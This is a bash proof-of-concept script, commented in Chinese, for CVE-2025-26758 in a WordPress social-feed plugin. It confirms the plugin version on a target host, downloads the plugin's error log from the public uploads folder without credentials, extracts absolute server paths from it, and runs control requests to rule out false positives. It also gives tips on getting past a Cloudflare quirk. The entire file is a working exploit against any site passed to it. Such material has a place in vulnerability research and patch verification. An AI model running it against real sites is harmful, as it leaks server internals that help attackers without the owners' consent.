#!/usr/bin/env bash
# CVE-2025-26758  Spotlight Social Media Feeds <= 1.7.1
# 插件错误日志固定落在 uploads 根目录，未认证可整份下载（含绝对路径/目录结构/调用栈）
# 前置：目标为 WordPress 且装着 spotlight-social-photo-feeds <= 1.7.1；无需任何凭据
# 用法：./poc.sh <wp-host>
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
TARGET="${1:?usage: ./poc.sh blog.example.com}"

# ① 版本确认：取目标自己的 readme，判据 Stable tag <= 1.7.1
curl -s -A "$UA" "https://$TARGET/wp-content/plugins/spotlight-social-photo-feeds/readme.txt" \
  | grep -i "Stable tag"

# ② 匿名直取日志（不要带 Cookie / Authorization / X-* 自定义头）
curl -s -A "$UA" -o spotlight-error-log.txt \
  -w 'HTTP %{http_code}  %{content_type}  %{size_download}B\n' \
  "https://$TARGET/wp-content/uploads/spotlight-error-log.txt"

# ③ 判据：首行 [ISO8601] 开头的时间戳 + 插件错误；栈帧里是绝对路径
head -5 spotlight-error-log.txt
grep -c '^\[20' spotlight-error-log.txt                                     # 日志条数
grep -oE '/home/[a-z0-9_]+/[A-Za-z0-9_./-]+' spotlight-error-log.txt | sort -u | head

# ④ 阴性对照（排除目录列举 / WAF 缓存造成的假 200）
curl -s -o /dev/null -w 'uploads 目录列举: %{http_code}\n' -A "$UA" "https://$TARGET/wp-content/uploads/"
curl -s -o /dev/null -w '随机文件名:       %{http_code}\n' -A "$UA" \
  "https://$TARGET/wp-content/uploads/spotlight-error-log-$(date +%s).txt"
#   期望：目录列举 404/403；随机文件名非 200。否则 200 不能归因到本漏洞。

# 备注：
# - HEAD 该 URL 可能被 Cloudflare 1009 拦成 403/17B，用 GET 判定，不要用 HEAD。
# - 文件按 ErrorLog::MAX_SIZE 滚动（约 1MB），会持续写入 —— 重复 GET 字节数稳定即同一份滚动日志。
# - 1.7.2 起改为写入 WP_DEBUG_LOG 的 debug.log；1.8.1 中 FALLBACK_FILE 标 @deprecated 1.7.2。
# - Patchstack CVE-2025-26758：影响 <=1.7.1，1.7.2 修复，Required privilege: Unauthenticated，CVSS 5.3。